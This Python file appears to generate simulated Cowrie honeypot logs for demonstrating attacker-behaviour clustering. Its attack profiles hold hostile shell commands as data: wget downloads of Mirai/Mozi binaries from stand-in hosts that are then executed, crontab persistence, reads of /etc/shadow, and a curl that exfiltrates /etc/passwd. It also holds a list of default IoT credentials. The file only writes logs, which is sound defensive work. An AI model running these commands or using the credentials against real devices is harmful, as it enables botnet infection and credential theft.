"""Generate realistic isolated Cowrie SSH/Telnet IoT honeypot JSON session logs.

100% safe, offline, and reproducible — models ~91.7% repetitive brute-force noise
and ~8.3% post-compromise Mirai/Mozi/Recon IoT intrusions across rotating IPs so
Attacker Behavioral DNA clustering can be demonstrated cleanly.
"""

from __future__ import annotations

import json
import random
import re
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any, List, Optional

from src.config import DATA_DIR, SAMPLE_LOG_PATH

DEFAULT_CREDS = [
    ("root", "admin"),
    ("root", "123456"),
    ("root", "xc3511"),
    ("admin", "admin"),
    ("root", "vizxv"),
    ("ubnt", "ubnt"),
    ("pi", "raspberry"),
    ("support", "support"),
    ("user", "12345"),
    ("root", "juantech"),
]

URL_RE = re.compile(r"https?://[^\s'\";]+")

ATTACK_PROFILES: List[dict[str, Any]] = [
    {
        "dna_label": "Mirai-Dropper Cluster #1",
        "family": "Mirai-ARM7",
        "commands": [
            "enable",
            "system",
            "shell",
            "sh",
            "cd /tmp || cd /var/run; wget http://198.51.100.44/bins/mirai.arm7 -O .m; chmod +x .m; ./.m iot.cam",
            "rm -rf .m",
        ],
        "probe_path": "/etc/hikvision_cam.cfg",
        "sensor": "iot-cam-decoy-01",
    },
    {
        "dna_label": "Mirai-Dropper Cluster #1",
        "family": "Mirai-MIPS",
        "commands": [
            "enable",
            "shell",
            "sh",
            "cd /tmp; wget http://198.51.100.44/bins/mirai.mips -O .x; chmod 777 .x; ./.x router.mips",
            "rm -rf .x",
        ],
        "probe_path": "/etc/dlink_router.conf",
        "sensor": "iot-router-decoy-02",
    },
    {
        "dna_label": "Mozi-P2P Persistence Cluster #2",
        "family": "Mozi-Bot",
        "commands": [
            "uname -a; cat /proc/cpuinfo",
            "busybox wget http://203.0.113.77:8080/mozi.m -O /tmp/mozi; chmod +x /tmp/mozi",
            "echo '@reboot /tmp/mozi' >> /etc/crontab",
            "/tmp/mozi",
        ],
        "probe_path": "/etc/crontab",
        "sensor": "iot-router-decoy-02",
    },
    {
        "dna_label": "Credential-Harvester Recon Cluster #3",
        "family": "IoT-Recon-Scanner",
        "commands": [
            "uname -m",
            "cat /etc/passwd; cat /etc/shadow",
            "netstat -antp || ss -tulnp",
            "curl -s http://203.0.113.91/exfil -d @/etc/passwd",
        ],
        "probe_path": "/etc/shadow",
        "sensor": "iot-nvr-decoy-03",
    },
]

LIVE_SCENARIOS: dict[str, dict[str, Any]] = {
    "mirai_arm7": {
        "label": "Mirai ARM7 Dropper",
        "protocol": "telnet",
        "dst_port": 2223,
        "sensor": "iot-cam-decoy-01",
        "commands": [
            "enable; system; shell; sh",
            "cd /tmp; wget http://198.51.100.44/bins/mirai.arm7 -O .m; chmod +x .m; ./.m iot.cam",
        ],
    },
    "mozi_persist": {
        "label": "Mozi Crontab Persistence",
        "protocol": "ssh",
        "dst_port": 2222,
        "sensor": "iot-router-decoy-02",
        "commands": [
            "uname -a; cat /proc/cpuinfo",
            "busybox wget http://203.0.113.77:8080/mozi.m -O /tmp/mozi; chmod +x /tmp/mozi",
            "echo '@reboot /tmp/mozi' >> /etc/crontab",
        ],
    },
    "recon_exfil": {
        "label": "Credential-Exfil Recon",
        "protocol": "ssh",
        "dst_port": 2222,
        "sensor": "iot-nvr-decoy-03",
        "commands": [
            "uname -m; netstat -antp",
            "cat /etc/passwd; cat /etc/shadow",
            "curl -s http://203.0.113.91/exfil -d @/etc/passwd",
        ],
    },
}


def _make_ip(rng: random.Random, subnet: str = "192.168.56") -> str:
    return f"{subnet}.{rng.randint(10, 245)}"


def _extract_first_url(cmd: str) -> Optional[str]:
    match = URL_RE.search(cmd)
    return match.group(0) if match else None


def generate_cowrie_dataset(
    total_sessions: int = 120,
    critical_sessions: int = 10,
    seed: int = 42,
    output_path: Path = SAMPLE_LOG_PATH,
) -> List[dict[str, Any]]:
    """Generate a list of Cowrie-format JSON events and save to disk."""
    rng = random.Random(seed)
    base_time = datetime(2026, 12, 7, 8, 0, 0, tzinfo=timezone.utc)
    events: List[dict[str, Any]] = []

    critical_indices = set(rng.sample(range(total_sessions), k=min(critical_sessions, total_sessions)))

    for idx in range(total_sessions):
        session_id = f"hp-{idx + 1:04d}"
        ts = base_time + timedelta(seconds=idx * rng.randint(25, 95))
        is_critical = idx in critical_indices
        src_ip = _make_ip(rng, "192.168.56" if is_critical else "10.0.42")
        protocol = rng.choice(["ssh", "telnet"])
        dst_port = 2222 if protocol == "ssh" else 2223
        sensor = rng.choice(["iot-cam-decoy-01", "iot-router-decoy-02", "iot-nvr-decoy-03"])

        events.append(
            {
                "eventid": "cowrie.session.connect",
                "timestamp": ts.isoformat(),
                "session": session_id,
                "src_ip": src_ip,
                "dst_port": dst_port,
                "protocol": protocol,
                "sensor": sensor,
            }
        )

        if not is_critical:
            attempts = rng.randint(1, 5)
            for a in range(attempts):
                user, pwd = rng.choice(DEFAULT_CREDS)
                ts_a = ts + timedelta(milliseconds=350 * (a + 1))
                events.append(
                    {
                        "eventid": "cowrie.login.failed",
                        "timestamp": ts_a.isoformat(),
                        "session": session_id,
                        "src_ip": src_ip,
                        "username": user,
                        "password": pwd,
                        "sensor": sensor,
                    }
                )
            dur = round(rng.uniform(0.8, 3.2), 2)
            events.append(
                {
                    "eventid": "cowrie.session.closed",
                    "timestamp": (ts + timedelta(seconds=dur)).isoformat(),
                    "session": session_id,
                    "src_ip": src_ip,
                    "duration": dur,
                    "sensor": sensor,
                }
            )
        else:
            profile = ATTACK_PROFILES[idx % len(ATTACK_PROFILES)]
            for a in range(rng.randint(1, 2)):
                user, pwd = rng.choice(DEFAULT_CREDS)
                events.append(
                    {
                        "eventid": "cowrie.login.failed",
                        "timestamp": (ts + timedelta(seconds=a + 1)).isoformat(),
                        "session": session_id,
                        "src_ip": src_ip,
                        "username": user,
                        "password": pwd,
                        "sensor": profile["sensor"],
                    }
                )

            login_user, login_pwd = rng.choice(DEFAULT_CREDS[:4])
            events.append(
                {
                    "eventid": "cowrie.login.success",
                    "timestamp": (ts + timedelta(seconds=3)).isoformat(),
                    "session": session_id,
                    "src_ip": src_ip,
                    "username": login_user,
                    "password": login_pwd,
                    "sensor": profile["sensor"],
                }
            )

            cmd_time = ts + timedelta(seconds=4)
            for c_idx, cmd in enumerate(profile["commands"]):
                cmd_time = cmd_time + timedelta(seconds=rng.randint(1, 3))
                events.append(
                    {
                        "eventid": "cowrie.command.input",
                        "timestamp": cmd_time.isoformat(),
                        "session": session_id,
                        "src_ip": src_ip,
                        "input": cmd,
                        "sensor": profile["sensor"],
                    }
                )
                extracted_url = _extract_first_url(cmd)
                if extracted_url:
                    events.append(
                        {
                            "eventid": "cowrie.session.file_download",
                            "timestamp": (cmd_time + timedelta(milliseconds=450)).isoformat(),
                            "session": session_id,
                            "src_ip": src_ip,
                            "url": extracted_url,
                            "outfile": f"/tmp/payload_{idx}_{c_idx}",
                            "sensor": profile["sensor"],
                        }
                    )

            duration = round((cmd_time - ts).total_seconds() + 1.5, 2)
            events.append(
                {
                    "eventid": "cowrie.session.closed",
                    "timestamp": (cmd_time + timedelta(seconds=1.5)).isoformat(),
                    "session": session_id,
                    "src_ip": src_ip,
                    "duration": duration,
                    "sensor": profile["sensor"],
                }
            )

    DATA_DIR.mkdir(parents=True, exist_ok=True)
    output_path.write_text(json.dumps(events, indent=2), encoding="utf-8")
    return events


def make_live_replay_attack(
    src_ip: str = "192.168.56.99",
    attack_type: str = "mirai_arm7",
) -> List[dict[str, Any]]:
    """Return a unique simulated IoT attack session for the live 3-scenario sandbox."""
    spec = LIVE_SCENARIOS.get(attack_type, LIVE_SCENARIOS["mirai_arm7"])
    now = datetime.now(timezone.utc)
    sid = f"hp-live-{now.strftime('%H%M%S')}-{uuid.uuid4().hex[:6]}"
    sensor = spec["sensor"]

    events: List[dict[str, Any]] = [
        {
            "eventid": "cowrie.session.connect",
            "timestamp": now.isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "dst_port": spec["dst_port"],
            "protocol": spec["protocol"],
            "sensor": sensor,
        },
        {
            "eventid": "cowrie.login.failed",
            "timestamp": (now + timedelta(seconds=1)).isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "username": "root",
            "password": "xc3511",
            "sensor": sensor,
        },
        {
            "eventid": "cowrie.login.success",
            "timestamp": (now + timedelta(seconds=2)).isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "username": "root",
            "password": "admin",
            "sensor": sensor,
        },
    ]

    t_cmd = now + timedelta(seconds=3)
    for idx, cmd in enumerate(spec["commands"]):
        t_cmd = t_cmd + timedelta(seconds=2)
        events.append(
            {
                "eventid": "cowrie.command.input",
                "timestamp": t_cmd.isoformat(),
                "session": sid,
                "src_ip": src_ip,
                "input": cmd,
                "sensor": sensor,
            }
        )
        url = _extract_first_url(cmd)
        if url:
            events.append(
                {
                    "eventid": "cowrie.session.file_download",
                    "timestamp": (t_cmd + timedelta(milliseconds=500)).isoformat(),
                    "session": sid,
                    "src_ip": src_ip,
                    "url": url,
                    "outfile": f"/tmp/live_payload_{idx}",
                    "sensor": sensor,
                }
            )

    events.append(
        {
            "eventid": "cowrie.session.closed",
            "timestamp": (t_cmd + timedelta(seconds=2)).isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "duration": round((t_cmd - now).total_seconds() + 2.0, 2),
            "sensor": sensor,
        }
    )
    return events


if __name__ == "__main__":
    evts = generate_cowrie_dataset()
    print(f"Generated {len(evts)} Cowrie events across 120 sessions -> {SAMPLE_LOG_PATH}")
